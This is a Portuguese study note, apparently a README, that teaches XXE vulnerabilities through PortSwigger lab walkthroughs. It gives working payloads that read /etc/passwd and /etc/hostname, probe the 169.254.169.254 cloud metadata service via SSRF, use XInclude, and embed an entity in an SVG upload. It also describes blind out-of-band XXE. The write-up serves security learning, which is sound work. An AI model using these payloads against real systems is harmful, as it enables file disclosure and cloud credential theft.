## XXE

XXE é uma vulnerabilidade que acontece quando uma aplicação processa documentos XML fornecidos por usuários e
permite que o interpretador XML (parser) resolva referências externas sem as restrições de segurança necessárias.

Isso pode permitir que dados externos sejam carregados pelo servidor, causando exposição de arquivos ou requisições inesperadas a outros sistemas.

### Oque é XML

XML é uma linguagem utilizada para organizar e transportar dados.

Imagine que um site tenha uma funcionalidade para consultar o estoque de um produto.

A aplicação pode enviar ao servidor:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
    <productId>123</productId>
</stockCheck>
```

```xml
<?xml ... ?> -> Declara o documento XML

<stockCheck> -> Elemento principal

<productId> -> Campo que contém o identificador do produto

123 -> Valor enviado ao servidor
```

### O que são entidades XML

Uma entidade funciona como uma referência a um valor.

Exemplo:

```xml
<?xml version="1.0"?>
<!DOCTYPE mensagem [
    <!ENTITY nome "Ronaldinho">
]>
<mensagem>
    Ola, &nome;!
</mensagem>
```

O parser pode interpretar &nome; como o texto Ronaldinho.

Assim, o resultado lógico seria:

```xml
<mensagem>
    Ola, Ronaldinho!
</mensagem>
```

Isso é uma entidade interna, pois seu valor está declarado dentro do próprio XML.

## Vulnerabilidades 

### 1) XXE para leitura de arquivos (File Retrieval)

Essa vulnerabilidade permite que o parser XML carregue arquivos locais do servidor e,
em determinadas condições, exponha seu conteúdo na resposta da aplicação.

Exemplo:

<img width="1471" height="781" alt="{D4A2D79E-B269-4945-8066-3C9EDFCC5CA0}" src="https://github.com/user-attachments/assets/defef244-0f1d-4081-93ac-06177d8430e2" />

```xml
<?xml version="1.0" encoding="UTF-8"?>
  <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><stockCheck>
      <productId>
          &xxe;
      </productId>
      <storeId>
          1
      </storeId>
    </stockCheck>
```

- DOCTYPE: introduz a definição do tipo de documento e sua DTD.
- ENTITY: declara uma entidade.
- xxe: nome escolhido para essa entidade.
- SYSTEM: indica que o conteúdo será obtido de um recurso externo.
- file:///etc/passwd: identifica um arquivo local.

### 2) XXE para SSRF (Server-Side Request Forgery)

Agora em vez de apontar para um arquivo, a referência externa aponta para uma URL.

<img width="1478" height="732" alt="{3E1D1D1D-AA14-402F-88BF-B1CB393DCB54}" src="https://github.com/user-attachments/assets/0c12ac59-baf8-429d-affe-f0142efb593b" />

```xml
<?xml version="1.0" encoding="UTF-8"?>
  <!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]><stockCheck>
    <productId>
        &xxe;
    </productId>
    <storeId>
        1
    </storeId>
  </stockCheck>
```
E agora explorando a sequencia de diretorios `http://169.254.169.254/latest/...` da API chegamos aos dados vulneraveis 
<img width="1474" height="663" alt="{5739D413-4A37-4D55-ABFA-8ED8EC02283E}" src="https://github.com/user-attachments/assets/c2e4d9f8-a818-4495-9ee8-ad714d9beec7" />

<img width="1473" height="775" alt="{B76B0B96-4879-4FBA-817A-0C8B3349B892}" src="https://github.com/user-attachments/assets/d0370f24-ee38-474a-990e-6c6c8abcf881" />

### 3) XInclude

XInclude (XML Inclusions) é um recurso do XML que permite incorporar o conteúdo de outros arquivos ou documentos dentro de um documento XML.

Nesse laboratório, a aplicação não envia diretamente um documento XML ao servidor. Ela envia parâmetros como productId e storeId, que são utilizados pelo backend na construção de um documento XML.

<img width="1469" height="773" alt="{67207CD6-927D-421A-BFED-1B8C3013458E}" src="https://github.com/user-attachments/assets/9735e135-35c8-4dec-9e6a-966c364c2fcd" />

Como resultado, o conteúdo incorporado foi interpretado como um identificador de produto inválido e retornado na mensagem de erro da aplicação

Payload: ```xml<foo xmlns:xi="http://www.w3.org/2001/XInclude">
<xi:include parse="text" href="file:///etc/passwd"/></foo>```

- foo: elemento XML de nome arbitrário.
- xmlns:xi: declaração do namespace utilizado pelo XInclude.
- xi:include: elemento responsável pela inclusão de conteúdo externo.
- parse="text": indica que o conteúdo será interpretado como texto, e não como XML.
- href: identifica o recurso externo.

### 4) XXE via File Upload

Alguns formatos de arquivos, como SVG e DOCX, utilizam XML em sua estrutura. Quando uma aplicação permite o upload desses arquivos, o servidor pode utilizar um parser XML para processar seu conteúdo.

A vulnerabilidade ocorre quando esse parser permite a resolução de entidades externas sem as devidas restrições de segurança, possibilitando a exposição de informações internas do servidor.

<img width="892" height="898" alt="{15FCABC9-46E9-46B2-9CCE-D584BFCA4CF2}" src="https://github.com/user-attachments/assets/abee5d92-b42b-43c3-b960-d4a272959792" />

Arquivo .svg:

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]>
    <svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">
        <text font-size="16" x="0" y="16">
            &xxe;
        </text>
    </svg>
```
```xml
- <!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]> -> Declara uma entidade externa chamada xxe,
associada ao arquivo que armazena o nome do host.
- &xxe; ->  Referencia a entidade anteriormente declarada.
Durante o processamento do XML, essa referência é substituída pelo conteúdo obtido, que será exibido como texto na imagem SVG.
```
Durante o processamento da imagem, o parser XML resolveu a entidade externa e substituiu sua referência pelo conteúdo do arquivo.

O renderizador SVG, por sua vez, interpretou esse conteúdo como texto, fazendo com que o hostname do servidor fosse exibido na imagem resultante.

<img width="1500" height="306" alt="{0AB76AE5-F764-4871-88CA-31CE57DF6A1A}" src="https://github.com/user-attachments/assets/e65293c8-a3fb-4b18-9fb8-5cb29c97d5de" />

### 5) Blind XXE

Blind XXE ocorre quando uma aplicação é vulnerável a XXE, mas não retorna o conteúdo das entidades externas na resposta HTTP.

Diferentemente do XXE convencional, não conseguimos observar diretamente o resultado do processamento da entidade. Por isso, utilizamos interações externas para identificar a existência da vulnerabilidade.

Essa técnica é chamada de Out-of-Band (OOB), pois utiliza um canal de comunicação diferente daquele da requisição original.

Funcionamento da técnica

Quando o parser XML resolve uma entidade externa associada a uma URL, o servidor pode realizar uma consulta DNS e uma requisição HTTP.

<img width="839" height="603" alt="{C6B76D65-A326-48E9-9A7D-409EB1EDCCED}" src="https://github.com/user-attachments/assets/45375664-2c43-42a8-881c-4def2ba9add4" />

##### Para resolver os labs de Blind XXE precisa-se de burp pago

## Exercicios: 

#### Básico: Portswigger
[Retrieve files](https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-retrieve-files)

[XXE SSRF](https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-perform-ssrf)

#### CTF:
[cyberacademy](https://learn.cylabacademy.org/library/376?page=1&search=soap)
